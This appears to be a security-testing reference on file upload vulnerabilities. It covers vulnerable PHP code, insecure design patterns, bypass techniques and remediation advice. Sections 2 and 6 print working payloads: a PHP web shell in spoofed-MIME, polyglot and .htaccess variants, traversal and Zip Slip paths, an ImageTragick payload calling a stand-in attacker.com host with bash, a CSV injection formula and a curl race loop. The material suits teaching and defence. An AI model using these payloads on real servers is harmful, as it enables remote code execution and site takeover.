# 📁 File Upload Vulnerability

File Upload vulnerabilities occur when an application **does not properly validate or restrict** files a user can upload, allowing an attacker to upload malicious content (e.g. a web shell) or abuse the upload mechanism to achieve **Remote Code Execution (RCE)**, **Stored XSS**, **Path Traversal**, **DoS**, or **SSRF**.

## 🧠 1. What is a File Upload Vulnerability?

Any feature that accepts files from a user is a potential attack surface:

- Profile picture / avatar upload
- Document / resume / CV upload
- Import features (CSV, XML, ZIP)
- Chat / support ticket attachments
- CMS media libraries
- Image conversion / resizing pipelines

If the server does not strictly validate **file type, extension, content, size, and destination**, an attacker can upload a file that is later executed, parsed, or served in a way that compromises the application.

## 📥 2. Vulnerable Code Example & Mechanics

### PHP Example

```php
<?php
// Unsanitized upload - trusts client-supplied extension/name
$target = "uploads/" . $_FILES["file"]["name"];
move_uploaded_file($_FILES["file"]["tmp_name"], $target);
?>
```

If an attacker uploads `shell.php` containing a web shell payload, and the `uploads/` directory is web-accessible and allows PHP execution, the server will execute attacker-controlled code when that file is requested:

```
GET /uploads/shell.php?cmd=id
```

## 📐 3. Insecure Design Patterns (Business Logic Flaws)

Even when extension/MIME filtering is solid, the upload feature can still be exploitable due to **design-level** flaws — no dedicated payload needed, just missing constraints.

### 3.1 Filename Collision → Overwrite

If the server stores files using the **client-supplied filename as-is**, two users can collide and overwrite each other's files:

```
site.ir/images/

user1 -> ali.jpg          → stored as site.ir/images/ali.jpg
user2 -> reza.jpg renamed to ali.jpg → stored as site.ir/images/ali.jpg

Result: user2's upload silently overwrites user1's file.
```

**Fix:** generate a random/UUID-based filename server-side; never trust the client's filename for storage.

### 3.2 No Limit on Upload Count

If there's no cap on how many files a single user/account can upload:

```
site.ir/uploadProfile

user1 -> a.jpg
user1 -> b.jpg
user1 -> c.jpg
user1 -> d.jpg
...
user1 -> 1000 files uploaded
```

This leads to storage exhaustion (DoS) and can also be abused to host unlimited attacker-controlled content (phishing pages, pirated files, malware distribution) on a trusted domain.

### 3.3 No File Size Limit

Repeated large uploads exhaust disk space, memory, or bandwidth:

```
user1 -> 1 GB file upload
user1 -> 1 GB file upload
user1 -> 1 GB file upload   (x N)  → Denial of Service
```

### 3.4 No Extension Restriction (Any Extension Allowed)

If literally any extension is accepted, the impact depends on what the file is later used for:

```
app.exe   -> malware/trojan distribution from a trusted domain
app.apk   -> malicious Android app distribution
app.html  -> Stored XSS (served and rendered in-browser)
app.svg   -> Stored XSS (SVG can embed <script>)
app.js    -> served as a script resource / supply-chain-style abuse
```

```
bank.ir/upload/app.exe
bank.ir/upload/app.apk
bank.ir/upload/app.js
```

Even without RCE, hosting arbitrary executables/scripts on a trusted domain (e.g. a bank's domain) is a serious **reputational and phishing** risk — victims trust links from `bank.ir`.

### 3.5 Filename Used in Path → Path Traversal

If the client-supplied `filename` is concatenated directly into the storage path without sanitization:

```
filename="a.jpg"              -> site.ir/images/a.jpg          (expected)
filename="../img/logo.jpg"    -> site.ir/img/logo.jpg          (traversal — escapes the uploads folder)
```

This can overwrite arbitrary files outside the intended directory (site assets, config files, cron jobs, etc.) depending on write permissions.

### 3.6 Web Shell via Server-Executed Extensions

Classic shell upload — if the stored file is placed in an executable path and the server executes it:

```
.asp / .aspx       (IIS / .NET)
.php                (PHP)
.jsp                (Java / Tomcat)
```

```
site.ir/upload/a.php  -> web shell, full RCE
```

**⚠️ Important — framework/stack dependent behavior:**

Classic "upload-a-script-extension" shells assume the server maps file extensions directly to an interpreter (Apache/PHP style). This does **not** hold for route-based frameworks, where the application code decides what runs — dropping a script file on disk does not make the server execute it just because of its extension:

- **Python (Django / Flask):** uploading `shell.py` to `/upload/shell.py` does **not** get executed — there is no route registered for it; it is just served as a static file, if served at all.
- **Go**
- **Node.js**
- **.NET Core**

All of these are **route-based**: execution only happens through code paths the developer explicitly wrote, not by extension.

**Lab example (OWASP-style training lab):**

```
Server: Werkzeug/3.0.6 Python/3.8.20  (Flask)

site.ir/upload/shell.py  -> uploading it is not enough; it won't execute as "shell.py"
```

For route-based stacks like this, uploading a script extension alone is **not** sufficient — exploitation requires a _different_ chained vulnerability (e.g. a Local File Inclusion/path traversal elsewhere that `import`s the uploaded `.py` module as code, a template injection, a misconfigured static-file handler that also executes CGI/WSGI scripts, or convincing a separate component to execute the file). Always confirm the actual execution context before assuming `.py`/`.js`/`.go` uploads are directly exploitable — check whether the uploaded path is served statically (safe) or passed into an `import`/`eval`/`exec`-like sink (exploitable).

### 3.7 Content-Type / Content-Disposition Mismatch

A minimal illustrative request showing the two client-controlled fields that are often trusted without cross-validation:

```
Content-Disposition: form-data; name="file"; filename="1.php"
Content-Type: text/php
```

Neither `filename` nor `Content-Type` is validated against the file's actual content here — both are attacker-controlled.

📚 Reference: [PayloadsAllTheThings – Upload Insecure Files](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)

## 📍 4. Attack Surface & Discovery

### Common Parameter Names

- **Upload fields:** `file`, `upload`, `attachment`, `image`, `avatar`, `document`, `media`, `photo`
- **Metadata fields:** `filename`, `filetype`, `mime`, `content-type`
- **Import/Export:** `import`, `csv`, `template`, `theme`, `plugin`

### Vulnerable Application Features

- **Profile/Avatar Uploads:** Rarely re-validated after initial release.
- **CMS/Plugin Upload Panels:** WordPress, Joomla, etc. — theme/plugin installers that accept ZIP files.
- **Document Converters:** PDF/Office-to-image pipelines (ImageMagick, LibreOffice, wkhtmltopdf).
- **Chat Attachments / Ticketing Systems:** Often less scrutinized than "core" features.
- **Bulk Import Tools:** CSV/XML importers that may trigger XXE or deserialization.
- **Cloud Storage Buckets / Pre-signed URLs:** Misconfigured S3/GCS buckets allowing arbitrary uploads or public write access.

### Discovery Techniques

- **Endpoint Enumeration:** Look for `/upload`, `/api/upload`, `/media`, `/import` via `ffuf`, Burp, or JS source review.
- **Client-Side Validation Review:** Check if extension/MIME filtering is done only in JavaScript (trivially bypassed by intercepting the request).
- **Response/Headers Analysis:** Check `Content-Disposition`, returned file path, and whether the upload directory is predictable or disclosed.
- **Error Message Analysis:** Verbose errors may reveal the storage path, allowed extensions, or backend library/version (e.g. ImageMagick version → known CVEs).

## 🧩 5. Context Fingerprinting

Before crafting payloads, determine how the file is handled:

1. **Validation Layer:** Is filtering done via extension, MIME type (`Content-Type` header), magic bytes/file signature, or actual content parsing?
2. **Storage Location:** Is the upload saved inside the webroot (directly executable/accessible) or outside it (served via a script)?
3. **Server Stack:** Identify the web server (Apache/Nginx/IIS) and language runtime (PHP/Node/Java/.NET) — this dictates which extensions and tricks are viable (e.g. `.htaccess` abuse only matters on Apache).
4. **Processing Pipeline:** Is the file just stored, or is it processed (resized, converted, parsed, unzipped, OCR'd)? Processing opens doors to library-specific exploits (ImageTragick, XXE, Zip Slip).

## 🧪 6. Testing Methodologies

### 6.1 Extension & Blacklist Bypass

Testing whether extension filtering can be bypassed:

```
shell.php
shell.PHP          --> Case variation
shell.php.jpg       --> Double extension
shell.pHp5
shell.phtml
shell.phar
shell.php%00.jpg    --> Null byte (legacy PHP < 5.3.4)
shell.php%20
shell.php.           --> Trailing dot (Windows strips it)
shell.php::$DATA     --> NTFS ADS (IIS)
shell.asp;.jpg       --> IIS semicolon trick
```

Alternate server-executable extensions worth trying per stack:

```
.php, .php3, .php4, .php5, .php7, .phtml, .phar, .pht   (PHP)
.jsp, .jspx                                              (Java/Tomcat)
.asp, .aspx, .cer, .asa                                  (IIS/.NET)
.cfm                                                      (ColdFusion)
.htaccess, .config                                        (config-based execution)
```

### 6.1b `.htaccess` Abuse (Apache — Any Extension → Execution)

When literally **any extension** is allowed, and the target runs **Apache** with `.htaccess` overrides enabled (`AllowOverride All`), uploading a crafted `.htaccess` file lets the attacker register a _harmless-looking_ extension to be executed as PHP — no `.php`/`.phtml`/etc. needed at all:

```apache
# Upload this as ".htaccess" into the upload directory first
Options +Indexes
AddHandler application/x-httpd-php .ali
```

Then upload the actual payload with the newly-registered extension:

```
shell.ali
<?php system($_GET['cmd']); ?>
```

```
site.ir/upload/shell.ali?cmd=id   -> executed as PHP
```

This works only if:

- The web server is **Apache** (not Nginx/IIS — `.htaccess` is Apache-specific),
- `.htaccess` overrides are permitted in that directory,
- The upload form accepts a file literally named `.htaccess` (no extension) — often missed by extension blacklists that only check for a trailing extension.

### 6.2 MIME Type / Content-Type Spoofing

Many filters only check the `Content-Type` header, which is client-controlled:

```
POST /upload HTTP/1.1
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
```

Simply change `Content-Type` to an allowed value (`image/png`, `image/jpeg`) while keeping the malicious extension and content.

### 6.3 Magic Byte / Content Validation Bypass

If the server checks the file's actual signature (magic bytes), prepend a valid header before the payload (polyglot file):

```
# Valid GIF magic bytes + PHP payload
GIF89a;
<?php system($_GET['cmd']); ?>
```

```
# Valid PNG header followed by embedded payload (for libraries that only peek at the start of the file)
\x89PNG\r\n\x1a\n
<?php system($_GET['cmd']); ?>
```

Tools: `exiftool` to inject payloads into EXIF metadata of a genuinely valid image (useful when the file is parsed/re-encoded, e.g. "GIFAR" or EXIF-based XSS/RCE).

### 6.4 Path Traversal via Filename

Testing whether the filename itself can control the destination path:

```
../../../../var/www/html/shell.php
..%2f..%2f..%2fshell.php
....//....//shell.php
/etc/cron.d/malicious
```

### 6.5 Archive-Based Attacks (Zip Slip / Decompression Bombs)

If the app unzips uploaded archives, test for path traversal inside the archive entries:

```
# Zip Slip - crafted entry name inside the zip
../../../../etc/cron.d/evilcron
```

Also test oversized/nested archives ("zip bombs") for Denial of Service.

### 6.6 Image Processing Library Exploits

If the file is re-processed (resized/converted), probe for known library vulnerabilities:

```
# ImageTragick (ImageMagick CVE-2016-3714) — crafted MVG/SVG payload passed as an image
push graphic-context
viewbox 0 0 640 480
fill 'url(https://attacker.com/command.php"|bash -c "id";)'
pop graphic-context
```

Also test SVG uploads for stored XSS (SVG can embed `<script>`), and for XXE/SSRF via `<image xlink:href="file:///etc/passwd">`.

### 6.7 CSV / XML Import Abuse

- **CSV Injection:** Prefix a cell with `=`, `+`, `-`, or `@` to trigger formula execution when the exported CSV is opened in Excel/Sheets: `=cmd|'/c calc'!A1`
- **XXE via uploaded XML/DOCX/XLSX (zipped XML):** Insert an external entity in the XML payload to read local files or trigger SSRF.

### 6.8 Race Condition (TOCTOU)

If the file is validated _after_ being briefly accessible on disk, rapidly re-request the uploaded path before validation/deletion completes:

```
# Upload shell.php, then hammer the predictable path in parallel
for i in $(seq 1 50); do curl -s http://target/uploads/shell.php?cmd=id & done
```

### 6.9 Size / Resource Exhaustion

Upload very large files or many small files in parallel to test for missing size limits or rate limiting (DoS).

## 🛡️ 7. Filter Evasion & Encoding Bypass Summary

|Technique|Bypasses|
|---|---|
|Double extension (`shell.php.jpg`)|Weak suffix-based extension checks|
|Null byte (`shell.php%00.jpg`)|Legacy string-termination bugs|
|Case variation (`shell.PhP`)|Case-sensitive blacklists|
|MIME header spoofing|Content-Type allowlists without content inspection|
|Magic byte prepending (polyglot)|Signature/magic-byte checks|
|Trailing dot/space, NTFS ADS, `;.jpg` (IIS)|Windows/IIS filename parsing quirks|
|Alternate executable extensions (`.phtml`, `.pht`, `.phar`)|Blacklists missing less common aliases|
|Archive entry traversal (Zip Slip)|Naive unzip logic|
|`.htaccess` upload + custom `AddHandler` (`.ali`, etc.)|Extension blacklists, when Apache allows per-directory overrides|
|Alternate PHP version-suffixed extensions (`.php5`, `.php7`)|Blacklists that only block `.php`|

## ✅ 8. Confirmation & Classification Matrix

|Result Type|Description|Verification Criterion|
|---|---|---|
|**Direct RCE**|Uploaded file is executed by the server|Command output returned when requesting the uploaded file (e.g. `uid=www-data`)|
|**Stored XSS**|Uploaded file (SVG/HTML/HTM) is served and rendered in-browser|JS executes in victim's browser session when the file is viewed|
|**Path Traversal / Overwrite**|Filename or archive entry controls destination|File appears outside the intended upload directory, or overwrites a sensitive file|
|**SSRF / XXE**|File processing triggers outbound requests or local file read|OOB interaction received, or file contents disclosed in response|
|**DoS**|Oversized/malicious file degrades service|Resource exhaustion, timeout, or crash observed|

_Note: Always confirm by requesting the uploaded file directly and observing actual execution/rendering — a "200 OK" on upload alone does not confirm exploitability. Check whether the storage path is predictable, disclosed in the response, or guessable (date-based, hash-based, sequential ID)._

## ⚒️ 9. Analysis Tools & Payload Repositories

- **Burp Suite:** Intercept/modify `Content-Type`, filename, and request structure; Burp Intruder for extension fuzzing.
- **exiftool:** Inject payloads into image metadata (EXIF-based attacks).
- **Upload Scanner (Burp extension):** Automated bypass technique fuzzing.
- **ffuf / Arjun:** Discover hidden upload endpoints and parameters.
- **Payload Resources:** [PayloadsAllTheThings - Upload Insecure Files](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)

## 🛡️ 10. Prevention & Remediation

- ✅ **Allowlist Extensions & MIME Types:** Validate against a strict allowlist, never a blacklist.
- ✅ **Verify File Content, Not Just Metadata:** Check actual file signature/magic bytes and, where possible, fully re-encode/re-process images rather than trusting the upload.
- ✅ **Store Outside the Webroot:** Save uploads in a non-executable location, served only through a controlled script/handler.
- ✅ **Randomize Filenames:** Never trust or reuse the client-supplied filename; generate a random name/UUID server-side.
- ✅ **Disable Script Execution in Upload Directories:** e.g. via web server config (`php_admin_flag engine off`, Nginx `location` blocks denying `.php` execution).
- ✅ **Set Size Limits & Rate Limiting:** Prevent resource exhaustion from large or bulk uploads.
- ✅ **Sandbox Processing Libraries:** Keep ImageMagick/LibreOffice/etc. patched and run in isolated/least-privileged environments.
- ✅ **Scan Uploaded Content:** Integrate antivirus/YARA scanning for known malicious patterns where applicable.

